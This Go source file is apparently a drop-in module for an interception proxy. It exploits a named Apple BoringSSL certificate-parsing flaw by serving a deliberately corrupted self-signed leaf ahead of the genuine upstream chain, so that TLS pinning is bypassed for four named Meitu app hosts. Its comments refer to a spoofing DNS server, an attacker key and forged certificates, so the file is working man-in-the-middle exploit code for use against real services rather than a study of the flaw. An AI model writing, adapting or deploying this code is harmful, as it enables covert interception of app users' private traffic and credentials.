// Package tls: CVE-2026-114015 (Apple libboringssl malformed-leaf) helper.
//
// DROP-IN for locket-proxy source as proxy/tls/boringfail.go.
// This file is self-contained and does not change the current certificate path.
// Call BoringFailCache.Certificate only for the Meitu canary (KH-MEITU) hosts.
//
// Serves: [malformed self-signed ECDSA P-256 leaf] + [genuine upstream chain].
// Go's crypto/tls signs CertificateVerify with PrivateKey and sends Certificate
// entries as given. Do not set tls.Certificate.Leaf for this certificate.
package tls

import (
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"errors"
	"fmt"
	"math/big"
	"net"
	"strings"
	"sync"
	"time"
)

const boringFailTTL = 6 * time.Hour
const boringFailNegTTL = 30 * time.Second

// MeituPinnedHosts are the four hosts with TrustKit pins in Meitu 12.25/12.26.
// Never enable this helper for hosts outside the canary allow-list.
var MeituPinnedHosts = map[string]bool{
	"api.xiuxiu.meitu.com":   true,
	"h5.xiuxiu.meitu.com":    true,
	"api.posters.meitu.com":  true,
	"api-sub.meitu.com":      true,
}

func normalizeHost(host string) string {
	return strings.TrimSuffix(strings.ToLower(strings.TrimSpace(host)), ".")
}

// publicResolver always resolves via public DNS, never the VPS spoofing DNS.
// This avoids a DNS loop and guarantees the chain comes from real Meitu.
func publicResolver() *net.Resolver {
	return &net.Resolver{
		PreferGo: true,
		Dial: func(ctx context.Context, network, address string) (net.Conn, error) {
			d := &net.Dialer{Timeout: 4 * time.Second}
			conn, err := d.DialContext(ctx, "udp", "1.1.1.1:53")
			if err == nil {
				return conn, nil
			}
			return d.DialContext(ctx, "udp", "8.8.8.8:53")
		},
	}
}

type boringCertEntry struct {
	cert    *tls.Certificate
	err     error
	fetched time.Time
}

// BoringFailCache holds the ephemeral attacker key and per-host certificates.
type BoringFailCache struct {
	mu     sync.Mutex
	key    *ecdsa.PrivateKey
	entries map[string]boringCertEntry
	resolver *net.Resolver
}

// NewBoringFailCache generates one ephemeral ECDSA P-256 key per process.
func NewBoringFailCache() (*BoringFailCache, error) {
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return nil, err
	}
	return &BoringFailCache{
		key:      key,
		entries:  make(map[string]boringCertEntry),
		resolver: publicResolver(),
	}, nil
}

// Certificate returns the CVE-2026-114015 chain for host:443.
// It returns an error when the genuine upstream chain cannot be fetched; the
// caller must fall back to the existing forged certificate or passthrough.
func (b *BoringFailCache) Certificate(ctx context.Context, host string) (*tls.Certificate, error) {
	host = normalizeHost(host)
	if host == "" {
		return nil, errors.New("boringfail: empty host")
	}
	cacheKey := host + ":443"

	b.mu.Lock()
	if e, ok := b.entries[cacheKey]; ok {
		maxAge := boringFailTTL
		if e.err != nil {
			maxAge = boringFailNegTTL
		}
		if time.Since(e.fetched) < maxAge {
			b.mu.Unlock()
			if e.err != nil {
				return nil, e.err
			}
			return e.cert, nil
		}
	}
	b.mu.Unlock()

	leaf, err := buildMalformedLeaf(host, b.key)
	if err != nil {
		return nil, fmt.Errorf("boringfail leaf: %w", err)
	}
	chain, err := fetchGenuineChain(ctx, b.resolver, host, 443)
	if err != nil {
		b.remember(cacheKey, nil, err)
		return nil, err
	}
	if len(chain) == 0 {
		err = errors.New("boringfail: upstream sent no certificates")
		b.remember(cacheKey, nil, err)
		return nil, err
	}

	certs := make([][]byte, 0, 1+len(chain))
	certs = append(certs, leaf)
	certs = append(certs, chain...)
	cert := &tls.Certificate{
		Certificate: certs,
		PrivateKey:  b.key,
	}
	b.remember(cacheKey, cert, nil)
	return cert, nil
}

func (b *BoringFailCache) remember(key string, cert *tls.Certificate, err error) {
	b.mu.Lock()
	b.entries[key] = boringCertEntry{cert: cert, err: err, fetched: time.Now()}
	b.mu.Unlock()
}

func fetchGenuineChain(ctx context.Context, resolver *net.Resolver, host string, port int) ([][]byte, error) {
	d := &net.Dialer{Resolver: resolver, Timeout: 8 * time.Second}
	cfg := &tls.Config{
		ServerName:         host,
		InsecureSkipVerify: true, // only for reading the real public chain
		NextProtos:         []string{"h2", "http/1.1"},
		MinVersion:         tls.VersionTLS12,
	}
	conn, err := tls.DialWithDialer(d, "tcp", net.JoinHostPort(host, fmt.Sprintf("%d", port)), cfg)
	if err != nil {
		return nil, fmt.Errorf("boringfail fetch %s: %w", host, err)
	}
	defer conn.Close()
	peers := conn.ConnectionState().PeerCertificates
	if len(peers) == 0 {
		return nil, fmt.Errorf("boringfail fetch %s: no peer certificates", host)
	}
	out := make([][]byte, 0, len(peers))
	for _, cert := range peers {
		out = append(out, append([]byte(nil), cert.Raw...))
	}
	return out, nil
}

func buildMalformedLeaf(host string, key *ecdsa.PrivateKey) ([]byte, error) {
	cn := host
	if len(cn) > 64 {
		cn = cn[:64]
	}
	serial, err := rand.Int(rand.Reader, new(big.Int).Lsh(big.NewInt(1), 159))
	if err != nil {
		return nil, err
	}
	now := time.Now()
	tmpl := &x509.Certificate{
		SerialNumber:          serial,
		Subject:               pkix.Name{CommonName: cn},
		NotBefore:             now.Add(-24 * time.Hour),
		NotAfter:              now.Add(365 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	if ip := net.ParseIP(host); ip != nil {
		tmpl.IPAddresses = []net.IP{ip}
	} else {
		tmpl.DNSNames = []string{host}
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, key.Public(), key)
	if err != nil {
		return nil, err
	}
	return corruptValidityTimes(der)
}

// corruptValidityTimes replaces the two time strings with 'X'. BoringSSL's
// minimal SPKI parser accepts the certificate; Apple Security.framework rejects
// it before iOS 18.7.13 / 27.3.1, and the vulnerable bridge skips index 0.
func corruptValidityTimes(der []byte) ([]byte, error) {
	d := append([]byte(nil), der...)

	readTLV := func(off int) (tag byte, contentStart, length, next int, err error) {
		if off+2 > len(d) {
			return 0, 0, 0, 0, errors.New("truncated DER TLV")
		}
		tag = d[off]
		p := off + 1
		l := int(d[p])
		p++
		if l&0x80 != 0 {
			n := l & 0x7f
			if n == 0 || n > 4 || p+n > len(d) {
				return 0, 0, 0, 0, errors.New("unsupported DER length")
			}
			l = int(new(big.Int).SetBytes(d[p : p+n]).Int64())
			p += n
		}
		if p+l > len(d) {
			return 0, 0, 0, 0, errors.New("DER TLV exceeds buffer")
		}
		return tag, p, l, p + l, nil
	}

	type tlv struct {
		tag          byte
		contentStart int
		contentLen   int
	}
	children := func(start, end int) ([]tlv, error) {
		var out []tlv
		p := start
		for p < end {
			tag, cs, cl, nx, err := readTLV(p)
			if err != nil {
				return nil, err
			}
			out = append(out, tlv{tag, cs, cl})
			p = nx
		}
		if p != end {
			return nil, errors.New("DER children misaligned")
		}
		return out, nil
	}

	tag, p, length, _, err := readTLV(0)
	if err != nil {
		return nil, err
	}
	if tag != 0x30 {
		return nil, errors.New("certificate is not a DER SEQUENCE")
	}
	top, err := children(p, p+length)
	if err != nil {
		return nil, err
	}
	if len(top) == 0 || top[0].tag != 0x30 {
		return nil, errors.New("missing TBSCertificate")
	}
	tbs := top[0]
	kids, err := children(tbs.contentStart, tbs.contentStart+tbs.contentLen)
	if err != nil {
		return nil, err
	}
	idx := 0
	if len(kids) > 0 && kids[0].tag == 0xA0 {
		idx = 1
	}
	if len(kids) <= idx+3 {
		return nil, errors.New("TBSCertificate has no validity field")
	}
	validity := kids[idx+3]
	if validity.tag != 0x30 {
		return nil, errors.New("validity is not a SEQUENCE")
	}
	times, err := children(validity.contentStart, validity.contentStart+validity.contentLen)
	if err != nil {
		return nil, err
	}
	if len(times) < 2 {
		return nil, errors.New("validity has fewer than two times")
	}
	for _, t := range times[:2] {
		if t.tag != 0x17 && t.tag != 0x18 {
			return nil, fmt.Errorf("unexpected time tag 0x%02x", t.tag)
		}
		if t.contentLen == 0 {
			return nil, errors.New("zero-length time")
		}
		for i := 0; i < t.contentLen; i++ {
			d[t.contentStart+i] = 'X'
		}
	}
	return d, nil
}
